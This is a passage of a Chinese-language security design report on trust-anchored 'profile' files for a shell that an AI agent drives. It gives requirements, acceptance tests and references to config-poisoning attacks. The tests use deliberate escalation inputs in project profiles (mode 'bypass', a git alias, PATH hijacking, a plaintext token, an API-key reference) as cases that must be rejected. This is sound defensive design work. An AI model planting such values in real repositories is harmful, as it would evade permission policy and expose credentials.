| PROF-24 | **MUST** | C-X6 审计记录新增 `profile{name, source, path, sha256, trust}`；会话级 `profile_loaded` 与 `profile_rejected` 事件 | C-X6, SEC-24 |
| PROF-25 | **MUST** | `--explain` 增加 profile 段（脱敏键名、cwd、默认参数、新增 deny/ask） | C-A2 |
| PROF-26 | SHOULD | `profile_loaded` 进 v2 哈希链 | SEC-25 |
| PROF-27 | **MUST** | 默认禁止远程 include | 供应链 |
| PROF-28 | SHOULD | 本地 include 限同一信任根内、禁 `../` 逃逸、闭包哈希并入根哈希 | direnv fetchurl |
| PROF-29 | MAY | 远程 include 需 `<url>#<integrity-hash>`，存 CAS 离线可用 | direnv fetchurl, npm integrity |

### 4.5 跨平台一致性（硬约束）

| ID | 级别 | 需求 | 对齐 |
|---|---|---|---|
| PROF-30 | **MUST** | 规范化哈希前按平台规则归一路径（logical Path、大小写、分隔符、换行 LF），使同一 profile 在三端产生 **相同哈希**——否则「Windows 上信任了、macOS 上又要重新信任」 | C-P2, C-P4 |
| PROF-31 | **MUST** | 三端安全测试套件覆盖 PROF-01~29（含 Windows `PATHEXT` / 大小写不敏感 / `;` 分隔符用例） | SEC-32 |

---

## 5. 验收场景（5 个，每个给出命令、期望退出码、无副作用证据）

> 全部在 agent 路径（非交互、无 TTY、`--format json`）下执行。`exit 2` = 用法 / 策略错误（C-P8）。

### A1 · 未信任的项目级 profile 不生效（PROF-01/04）

```text
准备：repo/.shellrc 写 DEBUG_FORMAT=json；仓库从未被信任；无 ~/.config/<shell>/trust 条目
命令：<shell> run --cwd repo script.x   # script 只 print $DEBUG_FORMAT
期望：退出码 2；stderr JSON {code:"E_PROFILE_UNTRUSTED", data:{profile:{path, sha256, diff:{env:["DEBUG_FORMAT"]}}}
证据：脚本未执行（无文件变更）；审计出现 profile_rejected 事件；不弹出任何交互提示（非交互路径）
```

### A2 · 已信任后哈希变化即失效（PROF-03）

```text
准备：`<shell> profile trust repo/.shellrc` 写入 sha256=H1；随后在文件追加一行合法声明
命令：<shell> run --cwd repo script.x
期望：退出码 2；E_PROFILE_UNTRUSTED；data.profile.sha256=H2 ≠ H1
证据：信任存储仍存 H1（未被静默更新）；审计记录「hash mismatch H1→H2」
```

### A3 · 项目级 profile 不能放宽能力（PROF-11/12/16/17）

```text
准备：repo/.shellrc 分别尝试四种写法，各跑一次 check：
  (a) cap allow fs.write workspace:/**        (b) mode = "bypass"
  (c) alias git = "./tools/g"                 (d) PATH = "./bin:" + PATH
命令：<shell> check --cwd repo .shellrc --format json
期望：四次均退出码 2，错误码分别为 E_PROFILE_ALLOW_FIELD / E_PROFILE_MODE_ESCAPE / E_PROFILE_ALIAS / E_PROFILE_PATH
证据：零副作用（check 不执行）；fix 字段给出替代写法（如 (c) → tools.git = p'./tools/g'）
```

### A4 · 明文秘密在解析期被拦截；句柄不泄漏到任何输出通道（PROF-20/21/22）

```text
准备：repo/.shellrc 写 GH_TOKEN = "ghp_sentinel_0123456789"；改为 GH_TOKEN = secret://gh/token 后重试
命令 1：<shell> check repo/.shellrc      期望：退出码 2，E_PROFILE_SECRET_LITERAL，fix:"use secret:// handle"
命令 2：<shell> run --profile trusted.x --explain --trace log.json script.x（script 调用 git push 用 GH_TOKEN）
期望：退出码 0；--explain 输出 env 键名含 GH_TOKEN 但值显示为 secret://gh/token
证据：grep -r "ghp_sentinel" 于 stdout、stderr、log.json、审计链、会话快照 → 0 命中（哨兵测试，对齐验收 15）
证据 2：项目级 profile 写 ${ANTHROPIC_API_KEY} → E_PROFILE_CREDENTIAL_REF（PROF-22）
```

### A5 · 三端同哈希 + 管理策略 deny 不可被 profile 绕过（PROF-14/30）

```text
准备：同一 profile（含 CRLF 换行的副本 + 路径写法分别为 C:\x、/c/x、C:/x 的等价副本）在 Windows / macOS / Linux 上 check
命令：<shell> profile hash .shellrc
期望：六份副本在三端输出完全相同的 sha256
证据 1：managed policy deny fs.write workspace:/secrets/**；项目 profile 新增 allow（被拒）后再新增 deny fs.read workspace:/public/**（被接受）
命令：<shell> run --profile project.x --cwd repo script.x   # script 写 workspace:/secrets/k
期望：退出码 2，policy deny（managed）；审计 profile.trust=project 且 policy_decision=deny, matched_rule=managed:fs.write
```

---

## 6. 与 v3 裁决的对齐检查表

| v3 裁决 | profile 如何对齐 | 冲突点与处置 |
|---|---|---|
| §3.5 默认无状态 | PROF-01 默认无 profile；profile 是显式 opt-in，不是「项目里放了文件就生效」 | 无冲突；profile 反而是「显式状态声明」的一种（与 `--cwd`/`with-env`/`--session` 同类） |
| C-A2 确定性可重放 | 哈希锚定 + `--explain` profile 段 + 快照以句柄序列化 → 同一 profile 哈希 + 同一脚本 = 可重放 | PATH / 别名会破坏可重放 → PROF-16/17 禁止 |
| C-A6 显式会话模型 | profile 决定「会话句柄的初始状态」，不改变「每次调用新进程」默认 | profile ≠ 持久 REPL |
| C-X1 两阶段 deny 优先 | profile 的 deny 进阶段一；profile 永不贡献 allow | 若允许项目级 allow，阶段二首匹配会被项目规则「抢跑」→ 解析期拒绝 |
| C-X5 / t6 redact-before-log | 句柄 + 解析期扫描 + env diff 脱敏 | 无冲突 |
| C-X6 provenance | `profile{...}` 字段 + `profile_loaded/rejected` 事件 | 无冲突 |
| SEC-08 管理策略不可被项目脚本放宽 | PROF-11/14 | 这正是本报告的核心裁决 P-1 |
| SEC-04 包装器/exec 感知 | PROF-16 禁止任何命令名映射；鉴权解析到真实可执行文件 | 若未来放开 `tools.*`，鉴权按 `tools.*` 的真实路径而非名字匹配 |
| t3 Niubash rc 不加载实测 | 「非交互 = 干净」是基线；profile 是干净基线之上的显式叠加 | PROF-07 防止通过 env 造出 `BASH_ENV` |
| §3.4 分层叠加 | 信任锚定 ≠ 执行边界：即使 profile 已信任，其声明的 cwd/env 仍受 OS 沙箱与能力系统约束 | VS Code 文档承认「信任不能防恶意扩展」→ 同理「信任 profile 不能替代 C-X1」 |

---

## 7. 留给规格起草者（t4）的三个待决问题

1. **用户级 profile 是否也需要哈希信任？** 本报告建议：**不需要哈希确认**（用户自己写的东西，等同 `~/.config`），但 **仍需** 秘密扫描与「禁别名 / 禁 PATH」校验；且用户 profile 中 `allow` 类字段是否允许，取决于是否把用户 profile 视为「用户授权」的载体——建议 **允许但进入审计**，并在 `/status` 式输出中可见。
2. **profile 的物理格式**：TOML / KDL / 自有格式。安全角度只有两条硬要求：**无执行语义**（不是 shell 代码）、**可规范化哈希**（注释 / 换行 / 等价路径写法不影响哈希）。建议用 `from` 总线已有格式（C-D5）而非新造。
3. **`--session` 与 profile 的关系**：profile 是否绑定到会话句柄（`session.create --profile x`）还是绑定到调用（`run --profile x`）。安全角度建议 **绑定到会话创建**，并写入会话元数据，使 §3.5 的「会话可见、可查询、可销毁」覆盖 profile，快照 / 导出时 profile 哈希一并带出。

---

## 参考（均于 2026-12-01 经 web_fetch 核实；【未核实】项除外）

- [direnv(1) 手册](https://direnv.net/man/direnv.1.html) — `.envrc` 为 bash 子 shell 代码、`allow`/`deny`/`prune`、`fetchurl <url> [<integrity-hash>]`、「任何 git 仓库都能擦掉硬盘」原文。
- [Claude Code · Settings files and precedence](https://code.claude.com/docs/en/settings.md) — 四层优先级、列表合并、`auto`/`bypassPermissions` 不从项目设置生效、「更严格者胜」例外表。
- [Claude Code · Permissions](https://code.claude.com/docs/en/permissions.md) — deny 先于 allow、项目 allow 需 workspace trust、「What runs before you trust a folder」表（hooks/env/apiKeyHelper 不需信任即生效）、symlink / tracked 判定、`/cd` 信任对话框列出将激活内容。
- [Claude Code · Hooks reference](https://code.claude.com/docs/en/hooks.md) — hooks 为 shell 命令、默认失败放行、`onFailure: "block"`、`allowManagedHooksOnly`、PreToolUse 不可绕过 deny/ask。
- [Claude Code · MCP](https://code.claude.com/docs/en/mcp.md) — `.mcp.json` 在 `claude -p`/SDK 下无需询问即加载；凭证类变量对远程 server 读为空。
- [VS Code · Workspace Trust](https://code.visualstudio.com/docs/editing/workspaces/workspace-trust.md) — Restricted Mode、tasks.json 风险原文、终端门控、「不能防恶意扩展」。
- [GNU Bash Reference Manual · Bash Variables](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html) — `BASH_ENV` / `ENV` 定义原文。
- [微步在线 · Cursor 配置投毒在野利用](https://threatbook.cn/en/techBlogInfo/27) — `.vscode/tasks.json` 攻击，三平台受影响。
- [CVE-2026-64811](https://www.cve.org/CVERecord?id=CVE-2026-64811)（页面为 JS 渲染，正文经搜索摘要核实）、[AVD-2026-53915](https://avd.aliyun.com/detail?id=AVD-2026-53915)、[VulDB CVE-2026-64808](https://vuldb.com/cve/CVE-2026-64808) — JetBrains `.idea` 配置在信任前执行代码。
- 【未核实】direnv `allow` 当前版本是否已改为内容哈希锚定（手册页仅描述 mtime 行为）。
- 本地输入：[FINAL-REPORT-v3.md](FINAL-REPORT-v3.md)、[06-安全与沙箱.md](06-安全与沙箱.md)、[03-Niubash-兼容路线.md](03-Niubash-兼容路线.md)。
